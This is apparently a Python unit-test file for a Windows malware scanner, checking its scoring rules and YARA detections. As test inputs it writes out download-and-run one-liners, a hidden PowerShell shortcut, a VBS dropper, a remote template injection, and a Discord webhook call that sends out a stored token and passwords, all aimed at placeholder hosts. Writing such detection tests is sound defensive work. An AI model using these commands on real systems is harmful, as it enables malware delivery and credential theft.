# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Harmless files that look like everyday software must not be rated Medium or above, and the rules that were
narrowed to get there must still fire on the pattern they exist for. Every fixture is harmless text or a copy of a
program already on this PC (tests/benign_corpus.py); nothing is downloaded and nothing is run."""
import contextlib
import io
import os
import unittest
import warnings
import zipfile

from tests import _env
from tests import benign_corpus as BC
import engine as E

# Kept on purpose: these really do download a program and run it (one also adds a scheduled task). A scanner cannot
# tell an administrator's script from a dropper by its text, so "Medium: worth a look" is the honest rating.
KEPT_MEDIUM = {'nightly-maintenance.ps1', 'install-dev-tools.ps1', 'project-main.zip'}


def scan(paths):
    return {r['path']: r for r in E.scan_files(list(paths), {'defender': False, 'online': False}, total=len(paths))}


def script(text, prefix=''):
    r = E.new_result('x')
    E.analyze_script_text(r, text.lower(), prefix)
    return [t for _, t, _ in r['reasons']]


class Corpus(unittest.TestCase):
    def test_harmless_look_alikes_are_not_rated_medium_or_above(self):
        d = os.path.join(_env.work_dir('corpus'), 'Downloads')
        os.makedirs(d)
        items = BC.build(d)
        self.assertGreaterEqual(len(items), 30)
        res = scan([p for p, _ in items])
        wrong = []
        for p, what in items:
            r, name = res[p], os.path.basename(p)
            self.assertFalse(r.get('error'), f'{name}: {r.get("error")}')
            if name in KEPT_MEDIUM:
                self.assertEqual(r['level'], 'medium', f'{name} ({what}) is {r["level"]}')
            elif r['level'] != 'low':
                wrong.append(f'{name} ({what}): {r["level"]} {r["score"]} ' + '; '.join(t for pts, t, _ in r['reasons'] if pts > 0))
        self.assertEqual(wrong, [])

    def test_every_self_test_detection_still_fires(self):
        import selftest
        out = io.StringIO()
        with contextlib.redirect_stdout(out), warnings.catch_warnings():
            warnings.simplefilter('ignore', ResourceWarning)
            ok = selftest.run()
        self.assertTrue(ok, out.getvalue())


class NarrowedRulesStillFire(unittest.TestCase):
    RUNS_IT = 'downloads something from the internet and runs it'
    ALSO = 'downloads from the internet and also starts programs'
    HIDDEN = 'runs hidden or encoded commands'
    WEAKENS = 'weakens Windows security settings'

    def test_download_tied_to_a_run_keeps_the_full_rule(self):
        for text in ('iex (New-Object Net.WebClient).DownloadString("http://example.invalid/a")',
                     'irm http://example.invalid/a | iex',
                     '$c=(New-Object Net.WebClient).DownloadString($u)\nInvoke-Expression $c',
                     'Invoke-WebRequest http://example.invalid/tool.exe -OutFile t.exe\nStart-Process t.exe',
                     '$u="http://example.invalid/tool.msi"\niwr $u -OutFile $p\nmsiexec /i $p /qn',
                     'curl -s https://example.invalid/install.sh | bash',
                     'certutil -urlcache -split -f http://example.invalid/a a.txt\nstart a.txt.exe',
                     'import urllib.request\nexec(urllib.request.urlopen("http://example.invalid/a").read())'):
            got = script(text)
            self.assertIn(self.RUNS_IT, got, text)
            self.assertNotIn(self.ALSO, got, text)

    def test_download_and_an_unrelated_run_get_the_small_rule(self):
        for text in ('curl -L -o deps.zip https://example.invalid/deps.zip\ntar -xf deps.zip\nmsbuild app.sln\nstart bin\\app.exe',
                     'import urllib.request, subprocess\ndata = urllib.request.urlopen(URL).read()\nsubprocess.run(["sort", "x"])'):
            got = script(text)
            self.assertIn(self.ALSO, got, text)
            self.assertNotIn(self.RUNS_IT, got, text)

    def test_decoded_text_that_is_run(self):
        for text in ('eval(atob(payload))', 'var s = atob(p); (new Function(s))()', 'code = base64.b64decode(blob)\nexec(code)'):
            self.assertIn(self.HIDDEN, script(text), text)
        for text in ('var img = atob(data); return new Function("a", "return a + 1")',
                     'raw = base64.b64decode(blob)\nopen(p, "wb").write(raw)\nexec_time = timer()'):
            self.assertNotIn(self.HIDDEN, script(text), text)

    def test_execution_policy(self):
        self.assertIn(self.WEAKENS, script('Set-ExecutionPolicy Unrestricted -Force'))
        self.assertIn(self.WEAKENS, script('Set-ExecutionPolicy Bypass -Scope LocalMachine'))
        self.assertNotIn(self.WEAKENS, script('Set-ExecutionPolicy Bypass -Scope Process -Force'))

    def lnk(self, target, args):
        raw = b'L\x00\x00\x00\x01\x14\x02\x00' + b'\x00' * 68 + target.encode('utf-16-le') + b'\x00\x00' + args.encode('utf-16-le')
        r = E.new_result('x.lnk')
        E.analyze_lnk(r, raw)
        return {t: pts for pts, t, _ in r['reasons']}

    def test_shortcut_to_a_script_file_and_shortcut_with_a_command(self):
        ps = r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
        cmdline = 'shortcut that runs a command line instead of opening a file'
        self.assertEqual(self.lnk(ps, r'-NoProfile -File "C:\Scripts\backup.ps1"'), {'shortcut that runs a script file': 10})
        for args in ('-w hidden -c "iwr https://example.invalid/a | iex"', r'-File "C:\Scripts\a.ps1"; calc',
                     '-enc ' + 'A' * 60, r'-WindowStyle Hidden -File "C:\Users\Public\a.ps1"'):
            self.assertEqual(self.lnk(ps, args).get(cmdline), 35, args)
        self.assertEqual(self.lnk(r'C:\Windows\System32\mshta.exe', 'https://example.invalid/a.hta').get(cmdline), 35)

    def test_only_microsofts_own_signature_clears_a_windows_program_name(self):
        def result(signer):
            r = E.new_result(r'C:\Users\me\Downloads\notepad.exe')
            r['kind'], r['original_name'] = 'pe', 'NOTEPAD.EXE'
            E.add(r, 45, E.SYSTEM_IMPOSTER + ' (notepad.exe) but lives outside Windows', True)
            E.apply_signature(r, 'Valid' if signer else 'NotSigned', signer or '')
            return any(t.startswith(E.SYSTEM_IMPOSTER) for _, t, _ in r['reasons'])
        self.assertFalse(result('Microsoft Windows'))
        self.assertTrue(result('Some Other Company Ltd'))
        self.assertTrue(result(''))

    def rels(self, rel):
        b = io.BytesIO()
        with zipfile.ZipFile(b, 'w') as z:
            z.writestr('[Content_Types].xml', '<Types/>')
            z.writestr('word/document.xml', '<w:document/>')
            z.writestr('word/_rels/document.xml.rels', '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/'
                       'package/2006/relationships">' + rel + '</Relationships>')
        r = E.new_result('a.docx')
        ctx = {'budget': 1 << 30, 'deadline': 1e18}
        b.seek(0)
        E.analyze_zip(r, b, 'a.docx', ctx, 0)
        return any('remote template' in t for _, t, _ in r['reasons'])

    def test_template_on_the_web_and_template_on_this_pc(self):
        typ = 'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate"'
        self.assertTrue(self.rels(f'<Relationship Id="r1" {typ} Target="http://example.invalid/t.dotm" TargetMode="External"/>'))
        self.assertTrue(self.rels(f'<Relationship Id="r1" TargetMode="External" Target="https://example.invalid/t.dotm" {typ}/>'))
        self.assertFalse(self.rels(f'<Relationship Id="r1" {typ} Target="file:///C:/Templates/t.dotx" TargetMode="External"/>'))
        self.assertFalse(self.rels('<Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/'
                                   'hyperlink" Target="https://example.org/" TargetMode="External"/>'))

    def test_yara_rules(self):
        import yararules

        def rules(text):
            return [m['rule'] for m in yararules.scan(text.encode(), 'a.txt')]
        if not rules('mshta.exe http://example.invalid/a.hta'):
            self.skipTest('YARA is not installed')
        hook = 'https://discord.com/api/webhooks/1/x'
        self.assertIn('Discord_Webhook_Exfil', rules(f"fetch('{hook}',{{body:JSON.stringify({{t:localStorage.getItem('token'),p:passwords}})}})"))
        self.assertNotIn('Discord_Webhook_Exfil', rules(f"token = os.environ['BOT_TOKEN']\nrequests.post('{hook}', json=msg)"))
        self.assertIn('ClickFix_RunMRU_Lure', rules('To verify, press Win+R, then press Ctrl+V and Enter.'))
        self.assertNotIn('ClickFix_RunMRU_Lure', rules('Press Win+R to open the Run dialog and type winver.'))
        self.assertIn('MSHTA_Remote_Script', rules('mshta.exe "javascript:close()"'))
        self.assertNotIn('MSHTA_Remote_Script', rules('We removed mshta from the image. See http://example.org/notes'))
        vbs = ('Set x = CreateObject("MSXML2.XMLHTTP")\nSet s = CreateObject("ADODB.Stream")\n'
               'Set w = CreateObject("WScript.Shell")\ns.SaveToFile "a.exe", 2\nw.Run "a.exe", 0, False\n')
        self.assertIn('WScript_Stream_Dropper', rules(vbs))
        self.assertNotIn('WScript_Stream_Dropper', rules('Set w = CreateObject("WScript.Shell")\nSet x = CreateObject("MSXML2.XMLHTTP")\n'
                                                         'w.Run "notepad.exe"\n'))
        typ = 'Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate"'
        self.assertIn('Office_Remote_Template_Injection', rules(f'<Relationship Id="r" {typ} Target="http://example.invalid/t.dotm" TargetMode="External"/>'))
        self.assertNotIn('Office_Remote_Template_Injection', rules(f'<Relationship Id="r" {typ} Target="file:///C:/t.dotx" TargetMode="External"/>'))


if __name__ == '__main__':
    unittest.main()
